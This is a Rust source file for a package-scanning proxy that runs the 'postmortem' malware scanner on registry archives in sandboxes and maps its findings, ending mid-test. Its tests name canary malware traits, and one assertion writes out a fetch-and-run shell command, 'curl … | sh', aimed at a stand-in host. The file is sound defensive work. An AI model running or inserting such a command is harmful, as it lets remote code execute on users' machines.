//! `postmortem` as an [`ArtifactScanner`] (RFC 0018 §6.3, issue #458).
//!
//! # Two runs, two sandboxes
//!
//! **Offline**, on the artifact. postmortem scans a *project directory*: it
//! finds the ecosystem from a lockfile at the root and walks the tree for
//! source-level signals. So the worker materialises one — the archive
//! extracted under the path the ecosystem keeps a dependency in, plus a
//! synthetic lockfile pinning only `(name, version)` — and runs
//!
//! ```text
//! postmortem scan <dir> --json -o - --no-config --no-progress --severity critical
//! ```
//!
//! with no network. The lockfile is written from the coordinate, **never by
//! invoking the ecosystem's own tool** (that is what runs `preinstall`), and
//! `--no-config` is not optional: postmortem otherwise auto-loads a
//! `postmortem.conf` from the scanned directory, which an attacker ships in
//! the tarball to suppress their own findings (§7). `--severity critical`
//! keeps the CI gate from turning a finding into a non-zero exit — exit 1 is
//! "the gate tripped", which is an answer; exit 2 is "no ecosystem
//! recognised", which is not.
//!
//! **Online** (`online = true`), on the coordinate only. In a second, clean
//! work directory holding the lockfile and manifest and no artifact byte:
//!
//! ```text
//! postmortem tree . --online --json -o - --no-progress
//! ```
//!
//! with the network, `HOME/.postmortem/config.yml` written from the scanner's
//! `endpoints` and `github_token`, and the worker's persistent cache mounted at
//! `HOME/.postmortem/cache` when one is configured. That cache is shared
//! across jobs, which is safe only because this run never reads the archive;
//! the offline run never gets it. The npm `timeline` runs here too. `--vulns`
//! is not passed: `osv` answers advisories, and vuln.mlab.sh allows 8
//! anonymous scans an hour.
//!
//! # Observed, not read
//!
//! On postmortem 2.9.3, the version `mise.toml` and `Containerfile.worker`
//! pin, with the canaries in the tests (a `curl | sh`, a base64 `eval`, a
//! credential read in each ecosystem's language): the offline scan reads the
//! source of npm, PyPI, RubyGems, Composer and Go archives, and of a crate —
//! `build.rs` included — but only under
//! `$CARGO_HOME/registry/src/<index>/<name>-<version>`, so that is where the
//! cargo layout puts it and the run sets `CARGO_HOME`. Before 2.9.3 a crate's
//! code is not read at all, which is why the version is read at startup
//! ([`reads_crate_code`]). A jar is bytecode and is never read. So on Maven,
//! and on cargo with an older binary, the scanner only
//! [`supports`](ArtifactScanner::supports) the kind with `online` on, and is
//! otherwise skipped with the startup warning every uncovered required
//! scanner gets.
//!
//! `scan`'s JSON (`findings[]` of `dependency`, `severity`, `category`,
//! `detail`, `location`, `evidence`) was first taken from 2.3.1; `tree`'s
//! (`roots[]` with `signals`, `severity`, `risk`) and its two failure signals,
//! `resolve-failed` (the registry did not answer) and `stats-failed` (the code
//! host did not), from 2.9.2 against live and dead endpoints. The `timeline`
//! shape (`releases[].events[].kind`) was observed on `left-pad`.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

use async_trait::async_trait;

use batlehub_core::entities::{Finding, FindingKind, ReasonCode, RegistryKind, Severity};
use batlehub_core::ports::{ArtifactScanner, ScanInput, ScannerError};

use super::extract::{extract_to, ExtractPolicy};
use super::subprocess::{self, Invocation, Sandbox};

pub const NAME: &str = "postmortem";

pub struct PostmortemScanner {
    pub command: PathBuf,
    pub sandbox: Sandbox,
    pub extract: ExtractPolicy,
    /// `tree --online` on the coordinate: repository reputation and
    /// publisher signals. Off by default.
    pub online: bool,
    /// `timeline <name>` for npm coordinates: the transition signals.
    pub timeline: bool,
    pub timeout: Duration,
    /// postmortem's `network.endpoints`; the keys were checked at config load.
    pub endpoints: BTreeMap<String, String>,
    /// Written into the sandbox's `config.yml`, never into its environment.
    pub github_token: Option<String>,
    /// Mounted writable at `~/.postmortem/cache` in the online sandbox only.
    pub cache_dir: Option<PathBuf>,
    /// `scan` category → the highest severity a finding of it keeps. The
    /// raw finding keeps postmortem's own.
    pub severity_caps: BTreeMap<String, Severity>,
    /// Directory name → the highest severity a finding located under a
    /// directory of that name keeps, after `severity_caps`. The raw finding
    /// keeps postmortem's own.
    pub directory_caps: BTreeMap<String, Severity>,
    /// Written to the offline run's `--config`; empty keeps `--no-config`.
    pub ignore: Vec<IgnoreRule>,
    /// The binary reads a crate's code (postmortem 2.9.3 and later): see
    /// [`reads_crate_code`]. Older ones answer clean on a crate they never
    /// read, so cargo is then covered online only.
    pub reads_crate_code: bool,
}

/// Whether `postmortem --version`'s output names a release that reads a
/// crate's code under `CARGO_HOME` (2.9.3). Its scan output does not say
/// whether a dependency was read, so the version is the only signal.
pub fn version_reads_crate_code(version_output: &str) -> bool {
    let Some(v) = version_output.split_whitespace().nth(1) else {
        return false;
    };
    let mut parts = v.trim_start_matches('v').split('.').map(str::parse::<u64>);
    match (parts.next(), parts.next(), parts.next()) {
        (Some(Ok(major)), Some(Ok(minor)), Some(Ok(patch))) => (major, minor, patch) >= (2, 9, 3),
        _ => false,
    }
}

/// Runs `command --version` once, at startup.
pub fn reads_crate_code(command: &Path) -> bool {
    std::process::Command::new(command)
        .arg("--version")
        .output()
        .ok()
        .filter(|o| o.status.success())
        .is_some_and(|o| version_reads_crate_code(&String::from_utf8_lossy(&o.stdout)))
}

/// The registry index directory a crate is unpacked under, inside the
/// sandbox's `CARGO_HOME`: postmortem reads any index name.
const CARGO_SRC: &str = ".cargo/registry/src/batlehub";

/// Bundler's install path for a gem: postmortem 2.9.3 looks for it under
/// `vendor/bundle/ruby/<abi>/gems/` and reads any ABI name. One level up,
/// the gem is walked as project code: no `install_hook`, attributed to
/// `<project>` (issue #458).
const GEM_SRC: &str = "vendor/bundle/ruby/3.3.0/gems";

/// One `[[ignore]]` of postmortem's `postmortem.conf`: a finding is
/// suppressed when every stated field matches, until `expires` (postmortem
/// enforces the date, and reports a lapsed rule on stderr).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct IgnoreRule {
    pub dependency: Option<String>,
    pub category: Option<String>,
    /// A glob, matched by postmortem against the finding's file.
    pub path: Option<String>,
    pub reason: String,
    pub expires: Option<String>,
}

/// The file the offline run reads with `--config`, beside the materialised
/// project and outside the extracted archive.
const CONF: &str = ".batlehub-postmortem.conf";

/// `[[ignore]]` tables in TOML. A JSON string is a valid TOML basic string.
fn render_ignore(rules: &[IgnoreRule]) -> String {
    let mut out = String::new();
    for r in rules {
        out.push_str("[[ignore]]\n");
        for (key, value) in [
            ("dependency", r.dependency.as_deref()),
            ("category", r.category.as_deref()),
            ("path", r.path.as_deref()),
            ("reason", Some(r.reason.as_str())),
            ("expires", r.expires.as_deref()),
        ] {
            if let Some(v) = value {
                out.push_str(&format!("{key} = {}\n", serde_json::Value::from(v)));
            }
        }
    }
    out
}

impl PostmortemScanner {
    /// The ecosystems postmortem covers, and how each keeps a dependency on
    /// disk: where the archive goes and what lockfile pins it.
    fn layout(kind: RegistryKind, name: &str, version: &str) -> Option<Layout> {
        let (dir, lockfile, lock_body) = match kind {
            RegistryKind::Npm => (
                format!("node_modules/{name}"),
                "package-lock.json",
                serde_json::json!({
                    "name": "batlehub-scan",
                    "version": "0.0.0",
                    "lockfileVersion": 3,
                    "requires": true,
                    "packages": {
                        "": { "name": "batlehub-scan", "version": "0.0.0",
                              "dependencies": { name: version } },
                        format!("node_modules/{name}"): { "version": version }
                    }
                })
                .to_string(),
            ),
            RegistryKind::Pypi => (
                format!("site-packages/{}", name.replace('-', "_")),
                "requirements.txt",
                format!("{name}=={version}\n"),
            ),
            RegistryKind::Cargo => (
                format!("{CARGO_SRC}/{name}-{version}"),
                "Cargo.lock",
                format!(
                    "# This file is automatically @generated by Cargo.\nversion = 4\n\n\
                     [[package]]\nname = \"{name}\"\nversion = \"{version}\"\n\
                     source = \"registry+https://github.com/rust-lang/crates.io-index\"\n"
                ),
            ),
            RegistryKind::Rubygems => (
                format!("{GEM_SRC}/{name}-{version}"),
                "Gemfile.lock",
                format!(
                    "GEM\n  remote: https://rubygems.org/\n  specs:\n    {name} ({version})\n\n\
                     PLATFORMS\n  ruby\n\nDEPENDENCIES\n  {name}\n"
                ),
            ),
            RegistryKind::Composer => (
                format!("vendor/{name}"),
                "composer.lock",
                serde_json::json!({
                    "packages": [{ "name": name, "version": version }],
                    "packages-dev": []
                })
                .to_string(),
            ),
            RegistryKind::Goproxy => (
                format!("vendor/{name}"),
                "go.sum",
                // A placeholder `h1:` module hash (32 zero bytes in base64), not a
                // credential — the secrets ruleset reads the shape as a bot token.
                // nosemgrep: generic.secrets.security.detected-telegram-bot-api-key.detected-telegram-bot-api-key
                format!("{name} {version} h1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n"),
            ),
            RegistryKind::Maven => (
                format!("target/dependency/{}", name.replace(':', "-")),
                "pom.xml",
                {
                    let (group, artifact) = name.split_once(':').unwrap_or(("unknown", name));
                    format!(
                        "<project><modelVersion>4.0.0</modelVersion><groupId>batlehub</groupId>\
                         <artifactId>scan</artifactId><version>0.0.0</version><dependencies>\
                         <dependency><groupId>{group}</groupId><artifactId>{artifact}</artifactId>\
                         <version>{version}</version></dependency></dependencies></project>\n"
                    )
                },
            ),
            _ => return None,
        };
        let manifest = match kind {
            RegistryKind::Npm => Some((
                "package.json".to_owned(),
                serde_json::json!({
                    "name": "batlehub-scan", "version": "0.0.0",
                    "dependencies": { name: version }
                })
                .to_string(),
            )),
            RegistryKind::Cargo => Some((
                "Cargo.toml".to_owned(),
                format!(
                    "[package]\nname = \"batlehub-scan\"\nversion = \"0.0.0\"\n\n\
                     [dependencies]\n{name} = \"={version}\"\n"
                ),
            )),
            RegistryKind::Composer => Some((
                "composer.json".to_owned(),
                serde_json::json!({ "require": { name: version } }).to_string(),
            )),
            RegistryKind::Goproxy => Some((
                "go.mod".to_owned(),
                format!("module batlehub-scan\n\ngo 1.22\n\nrequire {name} {version}\n"),
            )),
            RegistryKind::Rubygems => Some((
                "Gemfile".to_owned(),
                format!("source \"https://rubygems.org\"\ngem \"{name}\", \"{version}\"\n"),
            )),
            _ => None,
        };
        Some(Layout {
            dir,
            lockfile: lockfile.to_owned(),
            lock_body,
            manifest,
            gem_data: kind == RegistryKind::Rubygems,
        })
    }

    /// Put the archive where postmortem will look for it. An archive with a
    /// single wrapper directory (`package/`, `{name}-{version}/`) has it
    /// stripped, so the manifest sits where the ecosystem keeps it.
    fn materialise(
        &self,
        work: &Path,
        layout: &Layout,
        artifact: &[u8],
    ) -> Result<(), ScannerError> {
        let staging = work.join(".extract");
        let report = extract_to(artifact, &staging, &self.extract)?;
        tracing::debug!(
            files = report.files,
            bytes = report.bytes,
            "postmortem: archive extracted"
        );
        let target = work.join(&layout.dir);
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent).map_err(io_err)?;
        }
        let mut top: Vec<PathBuf> = std::fs::read_dir(&staging)
            .map_err(io_err)?
            .filter_map(|e| e.ok().map(|e| e.path()))
            .collect();
        let source = if top.len() == 1 && top[0].is_dir() {
            top.remove(0)
        } else {
            staging.clone()
        };
        std::fs::rename(&source, &target).map_err(io_err)?;
        if layout.gem_data {
            let inner = target.join("data.tar.gz");
            if inner.is_file() {
                let bytes = std::fs::read(&inner).map_err(io_err)?;
                let report = extract_to(&bytes, &target, &self.extract)?;
                tracing::debug!(files = report.files, "postmortem: gem data.tar.gz unpacked");
                std::fs::remove_file(&inner).map_err(io_err)?;
            }
        }
        Self::write_coordinate(work, layout)
    }

    /// The synthetic lockfile, and the manifest postmortem detects the
    /// ecosystem from, at the root of `work`.
    fn write_coordinate(work: &Path, layout: &Layout) -> Result<(), ScannerError> {
        std::fs::write(work.join(&layout.lockfile), &layout.lock_body).map_err(io_err)?;
        if let Some((name, body)) = &layout.manifest {
            std::fs::write(work.join(name), body).map_err(io_err)?;
        }
        Ok(())
    }

    /// The kinds whose archive the offline scan reads
    /// (`the_real_postmortem_answers_for_all_seven_ecosystems_as_the_spike_recorded`):
    /// a crate from 2.9.3 on, a jar never (bytecode).
    fn reads_source(&self, kind: RegistryKind) -> bool {
        matches!(
            kind,
            RegistryKind::Npm
                | RegistryKind::Pypi
                | RegistryKind::Rubygems
                | RegistryKind::Composer
                | RegistryKind::Goproxy
        ) || (kind == RegistryKind::Cargo && self.reads_crate_code)
    }

    /// `~/.postmortem/config.yml`, as JSON (a YAML 1.2 document postmortem
    /// 2.9.2 reads). `None` when there is nothing to override.
    fn config_yml(&self) -> Option<String> {
        if self.endpoints.is_empty() && self.github_token.is_none() {
            return None;
        }
        let mut doc = serde_json::json!({});
        if !self.endpoints.is_empty() {
            doc["network"] = serde_json::json!({ "endpoints": self.endpoints });
        }
        if let Some(token) = &self.github_token {
            doc["github_token"] = token.clone().into();
        }
        Some(doc.to_string())
    }

    /// The online runs' work directory: the coordinate and the config, and
    /// no artifact byte, so nothing in it is the attacker's.
    fn coordinate_dir(&self, layout: &Layout) -> Result<tempfile::TempDir, ScannerError> {
        let work = subprocess::work_dir("postmortem-online")?;
        Self::write_coordinate(work.path(), layout)?;
        if let Some(body) = self.config_yml() {
            use std::io::Write;
            use std::os::unix::fs::OpenOptionsExt;
            let dir = work.path().join(".postmortem");
            std::fs::create_dir_all(&dir).map_err(io_err)?;
            std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .mode(0o600)
                .open(dir.join("config.yml"))
                .and_then(|mut f| f.write_all(body.as_bytes()))
                .map_err(io_err)?;
        }
        Ok(work)
    }

    fn network_invocation(&self, work: &Path, args: Vec<String>) -> Invocation {
        Invocation {
            command: self.command.clone(),
            args,
            work_dir: work.to_path_buf(),
            needs_network: true,
            timeout: self.timeout,
            writable_binds: self
                .cache_dir
                .iter()
                .map(|c| (c.clone(), work.join(".postmortem/cache")))
                .collect(),
            env: Vec::new(),
        }
    }

    /// postmortem ignores a `config.yml` it cannot parse, says so on stderr
    /// and carries on against the public services. Load-time validation
    /// should make this unreachable; a postmortem that renames a key would
    /// not.
    fn config_was_ignored(stderr: &str) -> bool {
        stderr.contains("ignoring") && stderr.contains("config.yml")
    }

    /// The offline `scan` of the materialised archive, under no network.
    async fn offline_scan(
        &self,
        layout: &Layout,
        artifact: &[u8],
    ) -> Result<Vec<Finding>, ScannerError> {
        let work = subprocess::work_dir("postmortem")?;
        self.materialise(work.path(), layout, artifact)?;
        let mut args = [
            "scan",
            ".",
            "--json",
            "-o",
            "-",
            "--no-progress",
            "--severity",
            "critical",
        ]
        .map(String::from)
        .to_vec();
        // `--config` replaces the auto-loaded `postmortem.conf`, so the
        // archive's own still cannot reach the run (postmortem 2.9.2).
        if self.ignore.is_empty() {
            args.push("--no-config".into());
        } else {
            use tokio::io::AsyncWriteExt;
            let mut conf = tokio::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .open(work.path().join(CONF))
                .await
                .map_err(io_err)?;
            conf.write_all(render_ignore(&self.ignore).as_bytes())
                .await
                .map_err(io_err)?;
            // tokio's `write_all` returns with the write still in flight: without
            // the flush postmortem can read an empty `--config` and drop every rule.
            conf.flush().await.map_err(io_err)?;
            args.extend(["--config".into(), format!("./{CONF}")]);
        }
        let out = subprocess::run(
            &self.sandbox,
            &Invocation {
                command: self.command.clone(),
                args,
                work_dir: work.path().to_path_buf(),
                needs_network: false,
                timeout: self.timeout,
                writable_binds: Vec::new(),
                // Where the cargo layout puts the crate; postmortem does not
                // derive it from `HOME`.
                env: vec![(
                    "CARGO_HOME".into(),
                    work.path().join(".cargo").to_string_lossy().into_owned(),
                )],
            },
        )
        .await?;
        match out.status {
            // 0: clean or below the gate; 1: the gate tripped. Both answers.
            Some(0) | Some(1) => {}
            Some(2) => {
                return Err(ScannerError::Unsupported(format!(
                    "postmortem recognised no ecosystem in the materialised project ({})",
                    out.stderr_tail.trim()
                )))
            }
            Some(code) => {
                return Err(ScannerError::Crashed(format!(
                    "postmortem exited {code}: {}",
                    out.stderr_tail.trim()
                )))
            }
            None => return Err(ScannerError::Crashed("postmortem was killed".into())),
        }
        let doc = subprocess::parse_json(&out.stdout)?;
        Ok(self.map_scan(&doc))
    }

    /// `tree --online` on the coordinate in `work`.
    async fn online_tree(
        &self,
        work: &Path,
        name: &str,
        version: &str,
    ) -> Result<Vec<Finding>, ScannerError> {
        let args = [
            "tree",
            ".",
            "--online",
            "--json",
            "-o",
            "-",
            "--no-progress",
        ]
        .map(String::from)
        .to_vec();
        let out = subprocess::run(&self.sandbox, &self.network_invocation(work, args)).await?;
        if Self::config_was_ignored(&out.stderr_tail) {
            return Err(ScannerError::Other(
                "postmortem ignored the endpoints config it was given; refusing an answer \
                 from services this scanner was not pointed at"
                    .into(),
            ));
        }
        if out.status != Some(0) {
            return Err(ScannerError::Crashed(format!(
                "postmortem tree exited {:?}: {}",
                out.status,
                out.stderr_tail.trim()
            )));
        }
        let doc = subprocess::parse_json(&out.stdout)?;
        Self::map_tree(&doc, name, version)
    }

    /// `tree --online`'s root for the coordinate, one finding per signal.
    ///
    /// postmortem rates the package, not each signal, so every finding
    /// carries the root's `severity` (`info` is `low`). `new-publisher` and
    /// `dormant-release` are the transitions the timeline reports under the
    /// same codes; any other signal (`stale`, `low-stars`, …) is a
    /// `MALWARE_SIGNAL`, as socket maps an alert type it does not know.
    /// `resolve-failed` (the registry did not answer) is no answer at all,
    /// and an error. `stats-failed` (the code host did not) loses only the
    /// repository signals: the registry's still stand as findings, and with
    /// none of them it is an error too — never a clean result.
    fn map_tree(
        doc: &serde_json::Value,
        name: &str,
        version: &str,
    ) -> Result<Vec<Finding>, ScannerError> {
        let roots = doc
            .get("roots")
            .and_then(|r| r.as_array())
            .map(Vec::as_slice)
            .unwrap_or_default();
        let named = |r: &&serde_json::Value| {
            r.get("name")
                .and_then(|n| n.as_str())
                .is_some_and(|n| n.eq_ignore_ascii_case(name))
        };
        let Some(root) = roots.iter().find(named).or(match roots {
            [only] => Some(only),
            _ => None,
        }) else {
            return Err(ScannerError::Output(format!(
                "postmortem tree resolved no root for {name}@{version}"
            )));
        };
        let all: Vec<&str> = root
            .get("signals")
            .and_then(|s| s.as_array())
            .into_iter()
            .flatten()
            .filter_map(|s| s.as_str())
            .collect();
        let missed = |failed: &str| {
            ScannerError::Upstream(format!(
                "postmortem tree: {failed} for {name}@{version}; no reputation answer this scan"
            ))
        };
        if all.contains(&"resolve-failed") {
            return Err(missed("resolve-failed"));
        }
        let signals: Vec<&str> = all
            .iter()
            .copied()
            .filter(|s| *s != "stats-failed")
            .collect();
        if signals.len() < all.len() {
            if signals.is_empty() {
                return Err(missed("stats-failed"));
            }
            tracing::warn!(
                package = %format!("{name}@{version}"),
                "postmortem tree: the code host did not answer; repository signals missing"
            );
        }
        let severity = root
            .get("severity")
            .and_then(|s| s.as_str())
            .and_then(|s| match s {
                "info" => Some(Severity::Low),
                s => Severity::parse(s),
            });
        let risk = root.get("risk").and_then(|r| r.as_u64());
        let mut raw = root.clone();
        if let Some(obj) = raw.as_object_mut() {
            obj.remove("children");
        }
        Ok(signals
            .into_iter()
            .map(|signal| {
                let label = signal.split_once(" (").map_or(signal, |(l, _)| l);
                let (kind, code) = match label {
                    "new-publisher" => (FindingKind::Transition, ReasonCode::PublisherChanged),
                    "dormant-release" => (FindingKind::Transition, ReasonCode::DormantRelease),
                    _ => (FindingKind::MalwareSignal, ReasonCode::MalwareSignal),
                };
                let summary = match risk {
                    Some(risk) => format!("{signal} (at {version}, risk {risk})"),
                    None => format!("{signal} (at {version})"),
                };
                let mut f = Finding::new(
                    NAME,
                    kind,
                    code,
                    severity.unwrap_or_else(|| kind.default_severity()),
                    summary,
                )
                .with_raw(raw.clone());
                f.reference = Some(label.to_owned());
                f
            })
            .collect())
    }

    fn map_scan(&self, doc: &serde_json::Value) -> Vec<Finding> {
        let mut out = Vec::new();
        let Some(findings) = doc.get("findings").and_then(|f| f.as_array()) else {
            return out;
        };
        for f in findings {
            let category = f.get("category").and_then(|c| c.as_str()).unwrap_or("");
            let (kind, code) = match category {
                "install_hook" => (FindingKind::InstallHook, ReasonCode::InstallHook),
                "typosquat" => (FindingKind::Typosquat, ReasonCode::TyposquatSuspect),
                // `ioc`, `obfuscation`, `sensitive_api` and `persistence` are
                // malware signals, which is what the fallback below gives them.
                // Machine-audit categories (`unsigned`, `third_party_source`,
                // `tamper`, `policy`, `outdated`) describe a host, not an
                // artifact, and do not occur in a `scan`; anything else is a
                // category this build does not know and reports as a signal
                // rather than drops.
                _ => (FindingKind::MalwareSignal, ReasonCode::MalwareSignal),
            };
            let severity = f
                .get("severity")
                .and_then(|s| s.as_str())
                .and_then(Severity::parse)
                .unwrap_or_else(|| kind.default_severity());
            let severity = match self.severity_caps.get(category) {
                Some(cap) => severity.min(*cap),
                None => severity,
            };
            let raw_location = f.get("location").and_then(|l| l.as_str()).unwrap_or("");
            let severity = raw_location
                .split('/')
                .filter_map(|dir| self.directory_caps.get(dir))
                .fold(severity, |s, cap| s.min(*cap));
            let detail = f.get("detail").and_then(|d| d.as_str()).unwrap_or(category);
            let location = f
                .get("location")
                .and_then(|l| l.as_str())
                .map(|l| l.rsplit("/.extract/").next().unwrap_or(l))
                .map(|l| {
                    l.rsplit(['/'])
                        .take(3)
                        .collect::<Vec<_>>()
                        .into_iter()
                        .rev()
                        .collect::<Vec<_>>()
                        .join("/")
                })
                .unwrap_or_default();
            let summary = if location.is_empty() {
                detail.to_owned()
            } else {
                format!("{detail} ({location})")
            };
            let mut finding = Finding::new(NAME, kind, code, severity, summary).with_raw(f.clone());
            if let Some(evidence) = f.get("evidence").and_then(|e| e.as_str()) {
                finding.reference = Some(evidence.chars().take(120).collect());
            }
            out.push(finding);
        }
        out
    }

    /// The transitions *at the scanned version* (RFC 0018 §4.2): what
    /// changed between the previous release and this one.
    fn map_timeline(doc: &serde_json::Value, version: &str) -> Vec<Finding> {
        let mut out = Vec::new();
        let Some(releases) = doc.get("releases").and_then(|r| r.as_array()) else {
            return out;
        };
        let Some(release) = releases
            .iter()
            .find(|r| r.get("version").and_then(|v| v.as_str()) == Some(version))
        else {
            // The registry no longer lists it: the strongest transition of all.
            out.push(Finding::new(
                NAME,
                FindingKind::Transition,
                ReasonCode::UnpublishedUpstream,
                Severity::High,
                format!("version {version} is not in the registry's release history"),
            ));
            return out;
        };
        for event in release
            .get("events")
            .and_then(|e| e.as_array())
            .into_iter()
            .flatten()
        {
            let kind = event.get("kind").and_then(|k| k.as_str()).unwrap_or("");
            let code = match kind {
                "publisher_changed" | "maintainer_changed" => ReasonCode::PublisherChanged,
                "script_added" | "install_script_added" | "install_hook_added" => {
                    ReasonCode::InstallHookAdded
                }
                "repo_changed" | "repository_changed" | "repository_moved" => {
                    ReasonCode::RepositoryMoved
                }
                "dormancy" | "dormant" | "dormant_release" => ReasonCode::DormantRelease,
                "provenance_removed" | "attestation_removed" => ReasonCode::ProvenanceRemoved,
                // `first_release`, `deprecated` and the like are history, not
                // a transition compromises look like.
                _ => continue,
            };
            let detail = event.get("detail").and_then(|d| d.as_str()).unwrap_or(kind);
            out.push(
                Finding::new(
                    NAME,
                    FindingKind::Transition,
                    code,
                    Severity::Medium,
                    format!("{detail} (at {version})"),
                )
                .with_raw(event.clone()),
            );
        }
        out
    }
}

struct Layout {
    dir: String,
    lockfile: String,
    lock_body: String,
    /// The manifest postmortem detects the ecosystem from, beside the
    /// lockfile — `package.json` next to `package-lock.json`, `Cargo.toml`
    /// next to `Cargo.lock`. Observed: a lockfile alone is "no supported
    /// ecosystem detected".
    manifest: Option<(String, String)>,
    /// A `.gem` is a tar *of* tars — `metadata.gz`, `data.tar.gz`,
    /// `checksums.yaml.gz` — and the Ruby source is inside the second. The
    /// extraction policy does not descend nested archives (hostile input),
    /// so this one is opened deliberately, once, under the same ceilings:
    /// without it postmortem sees a gem directory holding two blobs and
    /// finds nothing (phase 0b, RFC 0018 §11 q1).
    gem_data: bool,
}

fn io_err(e: std::io::Error) -> ScannerError {
    ScannerError::Other(format!("io: {e}"))
}

#[async_trait]
impl ArtifactScanner for PostmortemScanner {
    fn name(&self) -> &str {
        NAME
    }

    fn supports(&self, kind: RegistryKind) -> bool {
        self.reads_source(kind)
            || (self.online && matches!(kind, RegistryKind::Cargo | RegistryKind::Maven))
    }

    fn needs_artifact(&self) -> bool {
        true
    }

    async fn scan(&self, input: &ScanInput) -> Result<Vec<Finding>, ScannerError> {
        let name = input.package.id.name.as_str();
        let version = input.package.id.version.as_str();
        let Some(layout) = Self::layout(input.kind, name, version) else {
            return Err(ScannerError::Unsupported(format!(
                "postmortem has no project layout for {}",
                input.kind
            )));
        };
        let mut findings = Vec::new();
        if self.reads_source(input.kind) {
            let Some(artifact) = input.artifact.as_ref() else {
                return Err(ScannerError::Unsupported(
                    "postmortem needs the artifact bytes and none were provided".into(),
                ));
            };
            findings = self.offline_scan(&layout, artifact).await?;
        } else if !self.online {
            return Err(ScannerError::Unsupported(format!(
                "this postmortem's offline scan does not read the code of a {} artifact; only \
                 `online = true` covers it",
                input.kind
            )));
        }

        let timeline = self.timeline && input.kind == RegistryKind::Npm;
        if !self.online && !timeline {
            return Ok(findings);
        }
        let net = self.coordinate_dir(&layout)?;
        if self.online {
            findings.extend(self.online_tree(net.path(), name, version).await?);
        }
        if timeline {
            let args = ["timeline", name, "--json", "-o", "-", "--no-progress"]
                .map(String::from)
                .to_vec();
            let out =
                subprocess::run(&self.sandbox, &self.network_invocation(net.path(), args)).await;
            match out {
                Ok(out) if out.status == Some(0) => {
                    let doc = subprocess::parse_json(&out.stdout)?;
                    findings.extend(Self::map_timeline(&doc, version));
                }
                Ok(out) => {
                    // The registry could not be reached, or the package is
                    // not on npmjs.org: the timeline is not an answer, and
                    // the scan's own findings stand.
                    tracing::warn!(
                        package = %input.package.id,
                        status = ?out.status,
                        "postmortem timeline did not answer; transition signals skipped"
                    );
                }
                Err(e) => {
                    tracing::warn!(package = %input.package.id, error = %e, "postmortem timeline failed");
                }
            }
        }
        Ok(findings)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use batlehub_core::entities::{PackageId, PackageMetadata};

    /// postmortem 2.3.1's output for the canary package: an install hook
    /// that pipes `curl` into `sh`, a base64 `eval`, a credential read.
    const SCAN: &str = include_str!("fixtures/postmortem-scan.json");
    /// `postmortem timeline left-pad --json`, trimmed to the interesting
    /// releases.
    const TIMELINE: &str = include_str!("fixtures/postmortem-timeline.json");

    fn scanner() -> PostmortemScanner {
        PostmortemScanner {
            command: PathBuf::from("postmortem"),
            sandbox: Sandbox {
                runtime: "none".into(),
                ..Sandbox::default()
            },
            extract: ExtractPolicy::default(),
            online: false,
            timeline: false,
            timeout: Duration::from_secs(60),
            endpoints: BTreeMap::new(),
            github_token: None,
            cache_dir: None,
            severity_caps: BTreeMap::new(),
            directory_caps: BTreeMap::new(),
            ignore: Vec::new(),
            reads_crate_code: true,
        }
    }

    fn online() -> PostmortemScanner {
        PostmortemScanner {
            online: true,
            ..scanner()
        }
    }

    fn input(kind: RegistryKind, name: &str, version: &str, artifact: Option<&[u8]>) -> ScanInput {
        let mut meta = PackageMetadata::minimal(
            PackageId::new("sec", name, version),
            serde_json::Value::Null,
        );
        meta.published_at = None;
        ScanInput {
            package: meta,
            kind,
            purl: format!("pkg:{kind}/{name}@{version}"),
            artifact: artifact.map(bytes::Bytes::copy_from_slice),
            sbom: None,
            listing: None,
        }
    }

    #[test]
    fn the_canary_run_maps_to_install_hook_and_malware_signal_findings() {
        let doc: serde_json::Value = serde_json::from_str(SCAN).unwrap();
        let findings = scanner().map_scan(&doc);
        assert_eq!(findings.len(), 4);
        let hooks: Vec<&Finding> = findings
            .iter()
            .filter(|f| f.code == ReasonCode::InstallHook)
            .collect();
        assert_eq!(hooks.len(), 2);
        assert!(hooks.iter().any(|f| f.severity == Severity::High
            && f.reference.as_deref() == Some("curl -s http://198.51.100.7/x.sh | sh")));
        let signals: Vec<&Finding> = findings
            .iter()
            .filter(|f| f.code == ReasonCode::MalwareSignal)
            .collect();
        assert_eq!(signals.len(), 2);
        assert!(signals
            .iter()
            .any(|f| f.summary.contains("obfuscation") && f.summary.contains("setup.js")));
        assert!(findings.iter().all(|f| f.scanner == "postmortem"));
    }

    /// T10 (RFC 0041 §4.5): the canary's last finding with its severity
    /// removed and a category this build does not know is a malware signal
    /// at `MalwareSignal`'s default, `high` (was `medium`), and is denied
    /// under the default profile.
    #[test]
    fn an_unstated_severity_on_an_unknown_category_is_high_and_denied() {
        use batlehub_core::entities::{SecurityPolicy, VerdictState};
        let mut doc: serde_json::Value = serde_json::from_str(SCAN).unwrap();
        let f = doc["findings"].as_array_mut().unwrap().last_mut().unwrap();
        f.as_object_mut().unwrap().remove("severity");
        f["category"] = "a_category_from_a_newer_postmortem".into();
        let findings = scanner().map_scan(&doc);
        let last = findings.last().unwrap();
        assert_eq!(last.kind, FindingKind::MalwareSignal);
        assert_eq!(last.severity, Severity::High);

        let now = chrono::Utc::now();
        let mut package = PackageMetadata::minimal(
            PackageId::new("npm", "evil-pad", "1.0.0"),
            serde_json::Value::Null,
        );
        package.published_at = Some(now - chrono::Duration::days(30));
        let mut policy = SecurityPolicy::defaults_for("npm");
        policy.required_scanners = vec![NAME.into()];
        let verdict = batlehub_core::services::verdict::evaluate(
            &package,
            vec![last.clone()],
            vec![NAME.into()],
            &policy,
            now,
            Some(now),
        );
        assert_eq!(verdict.state, VerdictState::Denied);
        assert_eq!(verdict.reason_codes, [ReasonCode::MalwareSignal]);
    }

    #[test]
    fn the_timeline_yields_the_transitions_at_the_scanned_version_only() {
        let doc: serde_json::Value = serde_json::from_str(TIMELINE).unwrap();
        // 1.1.0 is where left-pad changed hands and moved repository — two
        // transitions on one release, the event-stream pattern of §4.2.
        let at_110 = PostmortemScanner::map_timeline(&doc, "1.1.0");
        let codes: Vec<ReasonCode> = at_110.iter().map(|f| f.code).collect();
        assert!(codes.contains(&ReasonCode::PublisherChanged), "{codes:?}");
        assert!(codes.contains(&ReasonCode::RepositoryMoved), "{codes:?}");
        assert!(at_110.iter().all(|f| f.kind == FindingKind::Transition));
        assert!(
